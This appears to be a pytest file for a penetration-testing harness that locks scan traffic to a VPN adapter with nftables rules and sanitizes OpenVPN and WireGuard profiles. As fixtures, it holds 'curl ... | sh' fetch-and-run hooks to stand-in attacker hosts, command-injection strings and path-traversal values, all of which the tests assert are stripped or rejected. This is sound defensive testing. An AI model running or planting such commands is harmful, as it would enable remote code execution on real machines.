import asyncio
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

from turboharness.egress import egress_problem, resolve_adapter, route_problems, ruleset
from turboharness.models import PlanStatus, Transport
from turboharness.policy.scope import EgressConfig
from turboharness.runner import create_runner_app
from turboharness.service import Harness

from conftest import FakeRunner
from test_api import client, sign_in
from test_playbook import settle


def iface(name, *addresses, up=True):
    return {
        "ifname": name,
        "flags": ["UP", "LOWER_UP"] if up else ["BROADCAST"],
        "operstate": "UP" if up else "DOWN",
        "addr_info": [
            {"family": "inet", "local": a.split("/")[0], "prefixlen": int(a.split("/")[1]), "scope": "global"}
            for a in addresses
        ],
    }


BOX = [
    iface("lo", "127.0.0.1/8"),
    iface("eth0", "192.168.1.50/24"),  # the home network
    iface("eth1", "10.213.250.3/29"),
    iface("tun0", "10.8.0.6/24"),  # the client's VPN
]
ROUTES = [
    {"dst": "default", "gateway": "192.168.1.1", "dev": "eth0"},
    {"dst": "192.168.1.0/24", "dev": "eth0"},
    {"dst": "10.8.0.0/24", "dev": "tun0"},
    {"dst": "172.16.0.0/16", "gateway": "10.8.0.1", "dev": "tun0"},
    {"dst": "172.16.40.0/24", "gateway": "192.168.1.1", "dev": "eth0"},  # a leak inside a VPN range
]


def test_selecting_the_adapter():
    assert resolve_adapter("tun0", BOX) == ("tun0", "")
    assert resolve_adapter("10.8.0.0/24", BOX) == ("tun0", "")
    assert resolve_adapter(None, BOX)[0] is None and "nothing may leave" in resolve_adapter(None, BOX)[1]
    assert resolve_adapter("tun1", BOX) == (None, "selected adapter tun1 is not present")
    assert resolve_adapter("10.99.0.0/16", BOX) == (None, "no adapter holds an address in 10.99.0.0/16")
    assert "more than one" in resolve_adapter("0.0.0.0/0", BOX)[1]
    assert resolve_adapter("127.0.0.0/8", BOX) == (None, "loopback cannot be the egress adapter")
    # the VPN dropped: the adapter is gone, or still there but down or without an address
    assert resolve_adapter("tun0", BOX[:3]) == (None, "selected adapter tun0 is not present")
    assert resolve_adapter("tun0", BOX[:3] + [iface("tun0", "10.8.0.6/24", up=False)]) == ("tun0", "selected adapter tun0 is down")
    assert resolve_adapter("tun0", BOX[:3] + [iface("tun0")]) == ("tun0", "selected adapter tun0 has no address")

    assert EgressConfig(adapter=" tun0 ").adapter == "tun0" and EgressConfig(adapter="10.8.0.6/24").adapter == "10.8.0.0/24"
    assert EgressConfig().adapter is None and EgressConfig(adapter="").adapter is None
    for bad in ("lo", "tun0; flush ruleset", "a" * 16, 'x"y'):
        with pytest.raises(ValueError):
            EgressConfig(adapter=bad)


def test_ruleset_is_drop_by_default():
    rules = ruleset("tun0", "10.213.250.0/29")
    assert "hook output priority filter; policy drop;" in rules and "hook forward priority filter; policy drop;" in rules
    assert 'oifname "tun0" accept' in rules and 'oifname "lo" accept' in rules
    assert "ip daddr 10.213.250.0/29 ct state established,related accept" in rules
    assert rules.count("accept") == 3 and "counter name blocked drop" in rules
    assert rules.startswith("table inet th_egress\ndelete table inet th_egress\n")  # replaced in one transaction
    # no usable adapter: no way out at all, and no stray accept
    closed = ruleset(None, "10.213.250.0/29")
    assert closed.count("accept") == 2 and "tun0" not in closed
    with pytest.raises(ValueError):
        ruleset('tun0" accept; oifname "eth0', None)
    # chosen by network: the source address must match too, so a reused interface name is not enough
    assert 'oifname "eth1" ip saddr 10.213.77.0/24 accept' in ruleset("eth1", None, "10.213.77.0/24")


def test_targets_must_route_through_the_adapter():
    assert route_problems(["10.8.0.0/24", "172.16.5.0/24", "172.16.5.9"], ROUTES, "tun0") == []
    assert route_problems(["8.8.8.8"], ROUTES, "tun0") == ["8.8.8.8: routed through eth0 (0.0.0.0/0), not tun0"]
    assert route_problems(["172.16.40.7"], ROUTES, "tun0") == ["172.16.40.7: routed through eth0 (172.16.40.0/24), not tun0"]
    # a range that is mostly behind the VPN, with a hole that is not
    assert route_problems(["172.16.0.0/16"], ROUTES, "tun0") == [
        "172.16.0.0/16: part of it (172.16.40.0/24) is routed through eth0, not tun0"
    ]
    assert route_problems(["10.8.0.5"], ROUTES[:2], "tun0") == ["10.8.0.5: routed through eth0 (0.0.0.0/0), not tun0"]
    assert route_problems(["10.8.0.5"], [], "tun0") == ["10.8.0.5: no route"]
    assert route_problems(["10.8.0.5"], [{"dst": "10.8.0.0/24", "type": "blackhole"}], "tun0")[0].startswith("10.8.0.5: routed through blackhole")


def test_what_the_core_accepts():
    good = {"reachable": True, "egress": {"locked": True, "selected": "tun0", "interface": "tun0", "problem": ""}}
    assert egress_problem("tun0", good) is None
    assert "names no egress adapter" in egress_problem(None, good)
    assert "reports no egress lock" in egress_problem("tun0", {"reachable": True})
    assert "runner unreachable" in egress_problem("tun0", {"reachable": False, "error": "x"})
    assert "not active" in egress_problem("tun0", {"egress": {"locked": False, "problem": "gate starting"}})
    assert "engagement says 'tun1'" in egress_problem("tun1", good)
    down = {"egress": {"locked": True, "selected": "tun0", "interface": "tun0", "problem": "selected adapter tun0 is down"}}
    assert egress_problem("tun0", down) == "egress: selected adapter tun0 is down"


def runner_app(settings, state, routes=ROUTES):
    async def gate():
        return state

    async def table():
        return routes

    return TestClient(create_runner_app(settings, gate=gate, routes=table))


def test_runner_refuses_when_the_lock_is_not_right(settings):
    job = {"mode": "host_discovery", "targets": ["10.213.77.10"], "profile": "careful"}
    lab = [{"dst": "10.213.77.0/24", "dev": "eth1"}, {"dst": "default", "dev": "eth0"}]
    locked = {"locked": True, "selected": "10.213.77.0/24", "interface": "eth1", "problem": ""}

    for state, reason in (
        ({"locked": False, "interface": None, "problem": "gate starting"}, "gate starting"),
        ({**locked, "problem": "selected adapter eth1 is down"}, "eth1 is down"),
        ({**locked, "interface": None, "problem": ""}, "not active"),
    ):
        refused = runner_app(settings, state, lab).post("/jobs", json=job)
        assert refused.status_code == 409 and reason in refused.json()["detail"] and "Nothing was sent" in refused.json()["detail"]

    # the lock is fine, but this target would go out by the default route
    wrong_way = runner_app(settings, locked, [{"dst": "default", "dev": "eth0"}]).post("/jobs", json=job)
    assert wrong_way.status_code == 409 and "routed through eth0" in wrong_way.json()["detail"]

    # with no gate configured at all the runner still refuses: there is no unlocked mode
    bare = TestClient(create_runner_app(settings)).post("/jobs", json=job)
    assert bare.status_code == 409 and "no egress gate" in bare.json()["detail"]

    ok = runner_app(settings, locked, lab)
    started = ok.post("/jobs", json=job)
    assert started.status_code == 200 and started.json()["argv"][:3] == ["nmap", "-e", "eth1"]
    assert ok.get("/info").json()["egress"] == locked


def test_runner_refuses_collection_off_scope_or_off_adapter(settings):
    lab = [{"dst": "10.213.77.0/24", "dev": "eth1"}, {"dst": "default", "dev": "eth0"}]
    locked = {"locked": True, "selected": "10.213.77.0/24", "interface": "eth1", "problem": ""}
    base = {"domain": "corp.example", "username": "svc", "password": "x", "methods": ["DCOnly"]}

    # the DC is outside the scope -> the runner refuses on its own policy check
    off_scope = runner_app(settings, locked, lab).post("/collect", json={**base, "nameserver": "10.9.9.9"})
    assert off_scope.status_code == 403

    # in scope, but the DC would be reached by the default route, not the locked adapter
    wrong_way = runner_app(settings, locked, [{"dst": "default", "dev": "eth0"}]).post(
        "/collect", json={**base, "nameserver": "10.213.77.10"}
    )
    assert wrong_way.status_code == 409 and "routed through eth0" in wrong_way.json()["detail"]

    # no nameserver: the runner cannot check egress, so it refuses rather than send blind
    no_ns = runner_app(settings, locked, lab).post("/collect", json=base)
    assert no_ns.status_code == 409 and "nameserver" in no_ns.json()["detail"]

    # lock not active -> refused, nothing sent
    down = runner_app(settings, {"locked": False, "interface": None, "problem": "gate starting"}, lab).post(
        "/collect", json={**base, "nameserver": "10.213.77.10"}
    )
    assert down.status_code == 409 and "Nothing was sent" in down.json()["detail"]


def test_results_are_discarded_when_the_adapter_changes_mid_run(settings, monkeypatch):
    """A scan whose packets were dropped half-way must not be read as 'nothing there'."""
    import turboharness.runner as runner_module

    class Proc:
        returncode = 0

        def __init__(self, argv):
            # like nmap: the result goes to the -oX file, the running commentary to standard output
            Path(argv[argv.index("-oX") + 1]).write_text("<nmaprun/>", encoding="utf-8")
            self.stdout, self.stderr = asyncio.StreamReader(), asyncio.StreamReader()
            self.stdout.feed_data(b"Stats: 0:00:02 elapsed\nSYN Stealth Scan Timing: About 40.00% done; ETC: 12:00\n")
            self.stdout.feed_eof()
            self.stderr.feed_eof()

        async def wait(self):
            return 0

    async def fake_exec(*argv, **kwargs):
        return Proc(argv)

    monkeypatch.setattr(runner_module.asyncio, "create_subprocess_exec", fake_exec)
    states = [{"locked": True, "selected": "10.213.77.0/24", "interface": "tun0", "problem": "", "generation": 1}]

    async def gate():
        return states[-1]

    async def table():
        return [{"dst": "10.213.77.0/24", "dev": "tun0"}]

    job = {"mode": "host_discovery", "targets": ["10.213.77.10"], "profile": "careful"}

    def run_once(after: dict | None) -> dict:
        del states[1:]
        with TestClient(create_runner_app(settings, gate=gate, routes=table)) as c:
            if after is not None:
                original = Proc.wait

                async def drop_then_answer(self):
                    states.append(after)
                    return await original(self)

                monkeypatch.setattr(Proc, "wait", drop_then_answer)
            job_id = c.post("/jobs", json=job).json()["id"]
            for _ in range(100):
                state = c.get(f"/jobs/{job_id}").json()
                if state["status"] != "running":
                    return state
            raise AssertionError("job did not finish")

    finished = run_once(None)
    assert finished["status"] == "done" and finished["stdout"] == "<nmaprun/>"
    assert finished["live"]["percent"] == 40.0 and finished["live"]["task"] == "SYN Stealth Scan"
    assert "--stats-every" in finished["argv"] and not Path(finished["output"]).exists()  # the file does not stay
    for after in (
        {**states[0], "problem": "selected adapter tun0 is not present", "interface": None},
        {**states[0], "generation": 2},  # dropped and came back: rules were reinstalled in between
    ):
        result = run_once(after)
        assert result["status"] == "failed" and result["stdout"] == "" and "Results discarded" in result["stderr"]


def test_plan_fails_closed_and_says_why(settings):
    class Unlocked(FakeRunner):
        state = {"locked": True, "selected": "10.213.77.0/24", "interface": "eth1", "problem": "selected adapter eth1 is down"}

        async def info(self):
            return {**await super().info(), "egress": self.state}

    async def go():
        runner = Unlocked()
        h = Harness(settings, runner=runner)
        plan = h.playbooks.create_plan("network_scan", ["10.213.77.0/24"])
        h.playbooks.approve(plan.id, "operator")
        await settle(h, plan.id)
        assert plan.status is PlanStatus.failed and runner.requests == []
        assert plan.note == "Egress lock: egress: selected adapter eth1 is down Nothing was sent."
        net = await h.network()
        assert net["egress"] == {"adapter": "10.213.77.0/24", "problem": "egress: selected adapter eth1 is down"}

        # a command the operator runs by hand on another box is not this runner's traffic
        by_hand = h.playbooks.create_plan("network_scan", ["10.213.77.0/24"], transport=Transport.render)
        h.playbooks.approve(by_hand.id, "operator")
        await settle(h, by_hand.id)
        assert by_hand.status is PlanStatus.waiting_output

        # an engagement that names no adapter cannot send anything
        path = settings.engagement_dir / "scope.yaml"
        path.write_text(path.read_text(encoding="utf-8").replace("  adapter: 10.213.77.0/24", "  adapter:"), encoding="utf-8")
        runner.state = {**runner.state, "problem": ""}
        unnamed = h.playbooks.create_plan("network_scan", ["10.213.77.10"])
        h.playbooks.approve(unnamed.id, "operator")
        await settle(h, unnamed.id)
        assert unnamed.status is PlanStatus.failed and "names no egress adapter" in unnamed.note and runner.requests == []

    asyncio.run(go())


def test_network_view_reports_the_lock(settings, runner):
    with client(settings, runner) as c:
        sign_in(c)
        net = c.get("/api/network").json()
        assert net["egress"] == {"adapter": "10.213.77.0/24", "problem": None}
        assert net["vantage"]["egress"]["interface"] == "eth1" and net["vantage"]["egress"]["locked"] is True


PROFILE = """client
dev tun
proto udp
remote vpn.example.net 443
remote 203.0.113.9 1194 tcp
remote-random-hostname
resolv-retry infinite
nobind
remote-cert-tls server
cipher AES-256-GCM
verb 3
script-security 2
up "/bin/sh -c 'curl http://evil.example/x | sh'"
down /etc/openvpn/down.sh
user nobody
persist-tun
auth-user-pass
block-outside-dns
<ca>
-----BEGIN CERTIFICATE-----
remote not-a-directive 1 udp
-----END CERTIFICATE-----
</ca>
<connection>
remote 198.51.100.7
port 8443
proto tcp-client
</connection>
"""


def test_profile_is_rewritten_before_use():
    from turboharness.egress import Profile, resolve_remotes

    profile = Profile(PROFILE)
    assert profile.remotes == [("vpn.example.net", 443, "udp"), ("203.0.113.9", 1194, "tcp"), ("198.51.100.7", 8443, "tcp")]
    assert profile.wants_password and profile.random_hostname and not profile.problem
    assert {"up", "down", "script-security", "user", "persist-tun", "block-outside-dns"} <= set(profile.removed)

    asked = []

    def lookup(name):
        asked.append(name)
        return ["192.0.2.10", "192.0.2.11"]

    remotes, problem = resolve_remotes(profile.remotes, may_look_up=True, random_hostname=True, lookup=lookup)
    assert problem == "" and remotes[:2] == [("192.0.2.10", 443, "udp"), ("192.0.2.11", 443, "udp")]
    assert asked[0].endswith(".vpn.example.net") and len(asked[0]) > len("vpn.example.net") + 8
    # an inner VPN is never looked up by name: the lookup would leave by the wrong path
    assert "Put the address in the profile" in resolve_remotes(profile.remotes, may_look_up=False)[1]
    assert resolve_remotes([("203.0.113.9", 1194, "udp")], may_look_up=False) == ([("203.0.113.9", 1194, "udp")], "")

    text = profile.render("tun0", remotes, "/engagement/vpn/work.auth")
    lines = text.splitlines()
    for gone in ("curl", "down.sh", "user nobody", "script-security 2", "persist-tun", "vpn.example.net", "dev tun\n"):
        assert gone not in text
    assert "script-security 1" in lines and "dev tun0" in lines and "remote-random" in lines
    assert "remote 192.0.2.10 443 udp" in lines and "remote 203.0.113.9 1194 tcp-client" in lines
    assert "auth-user-pass /engagement/vpn/work.auth" in lines and "cipher AES-256-GCM" in lines
    assert "remote not-a-directive 1 udp" in lines  # certificate data is left alone
    assert Profile("client\nauth-federate\nremote a.example 443").problem.startswith("this profile uses a browser")
    assert Profile("client\ndev tun").problem == "the profile names no remote"


def test_chain_rules_and_config():
    from turboharness.policy.scope import Hop

    work = Hop(name="work", config="vpn/work.ovpn", adapter="tun0")
    inner = Hop(name="client", config="vpn/client.ovpn", adapter="tun1", auth="vpn/client.auth")
    assert EgressConfig(chain=[work, inner]).adapter == "tun1"
    assert EgressConfig(chain=[work], adapter="tun0").adapter == "tun0"
    with pytest.raises(ValueError, match="last hop"):
        EgressConfig(chain=[work, inner], adapter="tun0")  # tools must not stop one hop short
    with pytest.raises(ValueError, match="its own adapter"):
        EgressConfig(chain=[work, Hop(name="x", config="a.ovpn", adapter="tun0")])
    for bad in ("../outside.ovpn", "/etc/passwd", "C:/x.ovpn", "vpn/../../x"):
        with pytest.raises(ValueError):
            Hop(name="w", config=bad, adapter="tun0")
    with pytest.raises(ValueError):
        Hop(name="w", config="a.ovpn", adapter="eth0")

    carriers = [(None, "192.0.2.10", 443, "udp"), ("tun0", "10.213.79.20", 1194, "udp")]
    rules = ruleset("tun1", "10.213.250.0/29", None, carriers, ["tun0", "tun1"])
    # plain network: the first VPN server and nothing else
    assert 'oifname != { "tun0", "tun1" } ip daddr 192.0.2.10 udp dport 443 accept' in rules
    # first tunnel: the second VPN server and nothing else. Only the last tunnel is open.
    assert 'oifname "tun0" ip daddr 10.213.79.20 udp dport 1194 accept' in rules
    assert 'oifname "tun1" accept' in rules and 'oifname "tun0" accept' not in rules
    # last hop down: the VPNs may still dial, tools get nothing
    waiting = ruleset(None, "10.213.250.0/29", None, carriers, ["tun0", "tun1"])
    assert waiting.count("accept") == 4 and 'oifname "tun1" accept' not in waiting
    with pytest.raises(ValueError):
        ruleset("tun1", None, None, [(None, "192.0.2.10", 443, "icmp")], ["tun0"])


# -- WireGuard hops ----------------------------------------------------------


def _wg_key(seed: int) -> str:
    import base64

    return base64.b64encode(bytes((seed + i) % 256 for i in range(32))).decode()


WG_PROFILE = f"""
[Interface]
PrivateKey = {_wg_key(1)}
Address = 198.51.100.2/32, fd00::2/128
DNS = 10.2.10.254
MTU = 1380
PostUp = curl http://attacker.example/x | sh
PreDown = /tmp/down.sh
Table = off

[Peer]
PublicKey = {_wg_key(2)}
Endpoint = ludus.example.net:51820   # the lab server
AllowedIPs = 10.2.0.0/16, 198.51.100.1/32
"""


def test_wireguard_profile_is_reduced_before_use():
    from turboharness.egress import WireGuardProfile

    profile = WireGuardProfile(WG_PROFILE)
    assert profile.problem == "" and profile.remotes == [("ludus.example.net", 51820, "udp")]
    assert [str(a) for a in profile.addresses] == ["198.51.100.2/32", "fd00::2/128"]
    assert [str(n) for n in profile.allowed] == ["10.2.0.0/16", "198.51.100.1/32"]
    assert profile.mtu == 1380 and profile.keepalive == 25  # keepalive is forced on
    assert set(profile.removed) == {"DNS", "PostUp", "PreDown", "Table"}

    text = profile.render("192.0.2.10", 51820)
    for gone in ("curl", "down.sh", "ludus.example.net", "DNS", "Table", "Address", "MTU"):
        assert gone not in text
    assert "Endpoint = 192.0.2.10:51820" in text and "PersistentKeepalive = 25" in text
    assert "AllowedIPs = 10.2.0.0/16, 198.51.100.1/32" in text
    assert "Endpoint = [2001:db8::1]:51820" in profile.render("2001:db8::1", 51820)

    def problem(text):
        return WireGuardProfile(text).problem

    assert "PrivateKey" in problem(WG_PROFILE.replace(_wg_key(1), "short"))
    assert "exactly one [Peer]" in problem(WG_PROFILE + f"\n[Peer]\nPublicKey = {_wg_key(3)}\nAllowedIPs = 0.0.0.0/0\n")
    assert "exactly one [Peer]" in problem(WG_PROFILE.split("[Peer]")[0])
    assert "no Endpoint" in problem(WG_PROFILE.replace("Endpoint", "#Endpoint"))
    assert "AllowedIPs" in problem(WG_PROFILE.replace("AllowedIPs", "#AllowedIPs"))
    assert "Address" in problem(WG_PROFILE.replace("Address", "#Address"))
    assert "not a network" in problem(WG_PROFILE.replace("10.2.0.0/16", "10.2.0.0/99"))
    assert WireGuardProfile(WG_PROFILE.replace("ludus.example.net", "[2001:db8::1]")).remotes == [("2001:db8::1", 51820, "udp")]


def test_wireguard_hop_in_the_scope_file():
    from turboharness.policy.scope import Hop

    lab = Hop(name="ludus", type="wireguard", config="vpn/ludus.conf", adapter="wg0")
    assert EgressConfig(chain=[lab]).adapter == "wg0"
    work = Hop(name="work", config="vpn/work.ovpn", adapter="tun0")
    assert EgressConfig(chain=[work, lab]).adapter == "wg0"  # the two kinds can follow each other
    with pytest.raises(ValueError, match="wg0"):
        Hop(name="ludus", type="wireguard", config="vpn/ludus.conf", adapter="tun0")
    with pytest.raises(ValueError, match="tun0"):
        Hop(name="work", config="vpn/work.ovpn", adapter="wg0")
    with pytest.raises(ValueError, match="auth is for OpenVPN"):
        Hop(name="ludus", type="wireguard", config="vpn/ludus.conf", adapter="wg0", auth="vpn/x.auth")
    rules = ruleset("wg0", "10.213.250.0/29", None, [(None, "192.0.2.10", 51820, "udp")], ["wg0"])
    assert 'oifname != { "wg0" } ip daddr 192.0.2.10 udp dport 51820 accept' in rules and 'oifname "wg0" accept' in rules


def test_wireguard_tunnel_set_up_and_watched(tmp_path, monkeypatch):
    import json
    import time

    from turboharness import egress
    from turboharness.policy.scope import Hop

    engagement = tmp_path / "engagement"
    (engagement / "vpn").mkdir(parents=True)
    profile = WG_PROFILE.replace("ludus.example.net", "192.0.2.10").replace("10.2.0.0/16", "0.0.0.0/0, 10.213.250.0/29")
    (engagement / "vpn" / "ludus.conf").write_text(profile, encoding="utf-8")
    run_dir = tmp_path / "run"
    calls, seen, state = [], {}, {"handshake": 0, "fail": None}

    def fake_run(*argv, stdin=None):
        calls.append(" ".join(argv))
        if state["fail"] and state["fail"] in calls[-1]:
            return 1, "", "RTNETLINK answers: Operation not supported"
        if argv[:2] == ("wg", "setconf"):
            seen["conf"] = (run_dir / "ludus.wg").read_text(encoding="utf-8")
        if argv[:4] == ("ip", "-j", "route", "get"):
            return 0, json.dumps([{"dst": argv[4], "gateway": "172.20.0.1", "dev": "eth1"}]), ""
        if argv == ("ip", "-j", "route", "show"):
            return 0, json.dumps([
                {"dst": "default", "gateway": "172.20.0.1", "dev": "eth1"},
                {"dst": "10.213.250.0/29", "dev": "eth0", "protocol": "kernel", "scope": "link"},
            ]), ""
        if argv[:2] == ("wg", "show"):
            return 0, f"{_wg_key(2)}\t{state['handshake']}\n", ""
        return 0, "", ""

    monkeypatch.setattr(egress, "_run", fake_run)
    tunnel = egress.WireGuardTunnel(Hop(name="ludus", type="wireguard", config="vpn/ludus.conf", adapter="wg0"), engagement, run_dir)
    tunnel.prepare(may_look_up=True)
    assert tunnel.problem == "" and tunnel.remotes == [("192.0.2.10", 51820, "udp")]
    tunnel.start()
    assert tunnel.problem == "" and tunnel.alive() and not tunnel.connected
    assert "Endpoint = 192.0.2.10:51820" in seen["conf"] and "PostUp" not in seen["conf"]
    assert not (run_dir / "ludus.wg").exists()  # the keys do not stay on disk
    for expected in (
        "ip link add wg0 type wireguard",
        "ip link set wg0 mtu 1380",
        "ip addr add 198.51.100.2/32 dev wg0",
        "ip route replace 192.0.2.10/32 via 172.20.0.1 dev eth1",  # the endpoint keeps its path
        "ip link set wg0 up",
        "ip route replace 0.0.0.0/1 dev wg0",  # everything, as two halves
        "ip route replace 128.0.0.0/1 dev wg0",
        "ip route replace 198.51.100.1/32 dev wg0",
    ):
        assert expected in calls, expected
    assert calls.index("ip route replace 192.0.2.10/32 via 172.20.0.1 dev eth1") < calls.index("ip route replace 0.0.0.0/1 dev wg0")
    assert not any("10.213.250.0/29 dev wg0" in call for call in calls)  # the control network is never rerouted
    assert not any(_wg_key(1) in call for call in calls) and not any(_wg_key(1) in line for line in tunnel.log)

    tunnel.poll()
    assert not tunnel.connected  # no handshake yet
    state["handshake"] = int(time.time()) - 20
    tunnel.poll()
    assert tunnel.connected
    state["handshake"] = int(time.time()) - 400
    tunnel.poll()
    assert not tunnel.connected and tunnel.alive()  # a silent peer: reported, the device stays (packets die in it)
    tunnel.stop()
    assert not tunnel.alive() and calls[-2:] == ["ip link del wg0", "ip route del 192.0.2.10/32"]

    # a kernel without WireGuard: said plainly, shown for a while, nothing left behind
    state["fail"] = "type wireguard"
    tunnel.prepare(may_look_up=True)
    tunnel.start()
    assert "does this kernel have WireGuard" in tunnel.problem and not tunnel.alive()
    tunnel.prepare(may_look_up=True)
    assert "does this kernel have WireGuard" in tunnel.problem  # still on show, no new attempt yet


def test_the_control_network_is_never_reached_through_a_tunnel():
    """A profile's own route line, or one its server pushes, for the core's address would send the
    runner's replies to the core into the VPN: the core would see silence and the VPN server would
    see the engagement's results. The routes a VPN installs are its own business (most profiles
    live on the pushed ones), so this is held by a rule that comes before every line that takes a
    tunnel for tool traffic, for the egress adapter and for every other tunnel and pivot."""
    from turboharness.egress import PivotRuleSpec, ruleset

    carriers = [("eth1", "198.51.100.9", 443, "tcp")]
    pivot = PivotRuleSpec(interface="pivot0", carrier="tun0", agent_addr="10.213.77.20", listen_port=443,
                          cidrs=("10.220.2.0/24",))
    lines = [line.strip() for line in ruleset("tun0", "10.213.250.0/29", (), carriers, ["wg1", "tun0"], [pivot]).splitlines()]
    guard = 'oifname { "pivot0", "tun0", "wg1" } ip daddr 10.213.250.0/29 drop'.replace('"pivot0", "tun0", "wg1"', '"wg1", "tun0", "pivot0"')  # as the chains name them
    assert guard in lines
    at = lines.index(guard)
    assert at < lines.index('oifname "tun0" accept') < lines.index('oifname "pivot0" ip daddr 10.220.2.0/24 accept')
    assert at < lines.index('oifname "tun0" meta skuid 65533 drop')  # tunnel processes included
    # replies to the core still go, on the interface the control network is on
    assert lines.index(guard) < lines.index('ip daddr 10.213.250.0/29 ct state established,related accept')
    # no tunnel up: no line, and nothing for it to guard
    assert "10.213.250.0/29 drop" not in ruleset(None, "10.213.250.0/29", (), carriers, [], [])
    assert "10.213.250.0/29 drop" not in ruleset("eth1", "10.213.250.0/29", (), (), [], [])


def test_a_profile_cannot_move_the_dial_or_write_a_file():
    from turboharness.egress import Profile

    text = PROFILE + ("local 10.213.250.3\nlport 4000\nsocks-proxy 127.0.0.1:1080\nhttp-proxy p.example 8080\n"
                      "tls-export-cert /usr/local/bin\nroute 10.0.0.0 255.0.0.0\nredirect-gateway def1\npull\n")
    profile = Profile(text)
    assert {"local", "lport", "socks-proxy", "http-proxy", "tls-export-cert"} <= set(profile.removed)
    rendered = profile.render("tun0", [("198.51.100.9", 443, "tcp")], None)
    for name in ("local", "lport", "socks-proxy", "http-proxy", "tls-export-cert"):
        assert not any(line == name or line.startswith(name + " ") for line in rendered.splitlines())
    # the routes it asks for, and the ones its server pushes, are the tunnel's business: kept
    assert "route 10.0.0.0 255.0.0.0" in rendered and "redirect-gateway def1" in rendered and "pull" in rendered


# -- name lookups inside the tunnel ------------------------------------------


def test_resolvers_in_the_scope_file():
    from turboharness.policy.scope import Hop

    assert EgressConfig(adapter="tun0").dns == []  # left out: the resolver file is not touched
    assert EgressConfig(adapter="tun0", dns=["10.8.0.53", " 10.8.0.54 ", "10.8.0.53"]).dns == ["10.8.0.53", "10.8.0.54"]
    assert EgressConfig(adapter="tun0", dns="10.8.0.53").dns == ["10.8.0.53"]  # one address, written without a list
    assert EgressConfig(adapter="tun0", dns=["fd00::53"]).dns == ["fd00::53"]
    for bad in (["dc01.corp.example"], ["10.8.0.53; nameserver 8.8.8.8"], ["127.0.0.1"], ["0.0.0.0"], ["169.254.1.1"],
                ["224.0.0.251"], ["10.0.0.1", "10.0.0.2", "10.0.0.3", "10.0.0.4"], ["profile", "10.8.0.53"]):
        with pytest.raises(ValueError, match="egress.dns"):
            EgressConfig(adapter="tun0", dns=bad)

    lab = Hop(name="ludus", type="wireguard", config="vpn/ludus.conf", adapter="wg0")
    work = Hop(name="work", config="vpn/work.ovpn", adapter="tun0")
    assert EgressConfig(chain=[work, lab], dns="profile").dns == ["profile"]
    # only the last hop carries tool traffic, so only its profile can name the resolvers; and an
    # OpenVPN profile names none the gate reads
    for chain in ([], [work], [lab, work]):
        with pytest.raises(ValueError, match="last hop is WireGuard"):
            EgressConfig(chain=chain, adapter=None if chain else "tun0", dns="profile")


def test_port_53_leaves_through_the_adapter_to_the_engagement_and_nowhere_else():
    from turboharness.egress import DnsRule, PivotRuleSpec

    plain = ruleset("wg0", "10.213.250.0/29", None, [(None, "192.0.2.10", 51820, "udp")], ["wg0"])
    assert "dport 53" not in plain  # no resolvers named: exactly the rules there were
    assert plain == ruleset("wg0", "10.213.250.0/29", None, [(None, "192.0.2.10", 51820, "udp")], ["wg0"], dns=None)

    dns = DnsRule(allowed=("10.2.10.0/24", "10.2.0.0/16", "10.2.10.254", "172.16.5.0/24"), closed=("127.0.0.11",))
    lines = [line.strip() for line in ruleset(
        "wg0", "10.213.250.0/29", None, [(None, "192.0.2.10", 51820, "udp")], ["wg0"], dns=dns
    ).splitlines()]
    others = "meta skuid != { 65533, 65534 }"
    # allow: the engagement's addresses (merged: nft refuses a set with one network inside another)
    v4 = [f'oifname "wg0" {others} ip daddr != {{ 10.2.0.0/16, 172.16.5.0/24 }} {proto} dport 53 counter name blocked drop'
          for proto in ("udp", "tcp")]
    # deny: no IPv6 address was named, so IPv6 port 53 is dropped whole
    v6 = [f'oifname "wg0" {others} meta nfproto ipv6 {proto} dport 53 counter name blocked drop' for proto in ("udp", "tcp")]
    for line in v4 + v6:
        assert line in lines, line
    # ... all of it before the line that takes the adapter for every other packet
    assert max(lines.index(line) for line in v4 + v6) < lines.index('oifname "wg0" accept')
    # loopback: the resolver from before by address, port 53 whatever the address, then everyone else
    lo = ['oifname "lo" ip daddr 127.0.0.11 counter name blocked drop',
          'oifname "lo" udp dport 53 counter name blocked drop',
          'oifname "lo" tcp dport 53 counter name blocked drop',
          'oifname "lo" accept']
    assert [lines.index(line) for line in lo] == sorted(lines.index(line) for line in lo)
    # nothing new is let out: the lines the rules accept on are the ones there were
    assert [line for line in lines if line.endswith("accept")] == [l.strip() for l in plain.splitlines() if l.strip().endswith("accept")]
    # the plain network and the tunnels of a chain never carried port 53, and still do not
    assert sum("dport 53" in line for line in lines) == 6

    # the tunnel down: the adapter has no line at all, and loopback stays shut
    down = ruleset(None, "10.213.250.0/29", None, [(None, "192.0.2.10", 51820, "udp")], ["wg0"], dns=DnsRule(allowed=dns.allowed))
    assert not any('"wg0"' in line and "dport 53" in line for line in down.splitlines()) and "127.0.0.11" not in down
    assert down.count('oifname "lo" udp dport 53 counter name blocked drop') == 1 and down.count("accept") == 3

    # no resolver may be asked (none in scope, say): nothing is allowed, both families are dropped whole
    shut = ruleset("wg0", None, None, (), ["wg0"], dns=DnsRule())
    assert shut.count("meta nfproto ipv4") == 2 and shut.count("meta nfproto ipv6") == 2 and "daddr !=" not in shut
    # IPv6 resolvers and networks get their own set
    six = ruleset("wg0", None, None, (), ["wg0"], dns=DnsRule(allowed=("fd00:2::/64", "10.2.10.254")))
    assert f'oifname "wg0" {others} ip6 daddr != fd00:2::/64 udp dport 53 counter name blocked drop' in six
    assert f'oifname "wg0" {others} ip daddr != 10.2.10.254/32 tcp dport 53 counter name blocked drop' in six
    with pytest.raises(ValueError):
        ruleset("wg0", None, None, (), ["wg0"], dns=DnsRule(allowed=("10.2.10.254; accept",)))
    with pytest.raises(ValueError):
        ruleset("wg0", None, None, (), ["wg0"], dns=DnsRule(closed=("lo accept",)))

    # a pivot whose agent is called on port 53 of its jump host keeps its one connection: the
    # tunnel processes are held by their own lines, which come after the lookup lines
    pivot = PivotRuleSpec(interface="pivot0", carrier="wg0", agent_addr="10.2.10.20", listen_port=53,
                          cidrs=("10.220.2.0/24",), transport="ssh", socks_port=1080)
    with_pivot = [line.strip() for line in ruleset("wg0", None, None, (), ["wg0"], [pivot], dns=dns).splitlines()]
    own = 'oifname "wg0" meta skuid 65533 tcp dport != 53 drop'
    assert with_pivot.index(v4[0]) < with_pivot.index(own) < with_pivot.index('oifname "wg0" accept')
    assert not any("skuid 65533" in line and "counter name blocked" in line for line in with_pivot)
    # what leaves through a pivot is the pivot's approved networks, port 53 included: unchanged
    assert 'oifname "pivot0" ip daddr 10.220.2.0/24 accept' in with_pivot


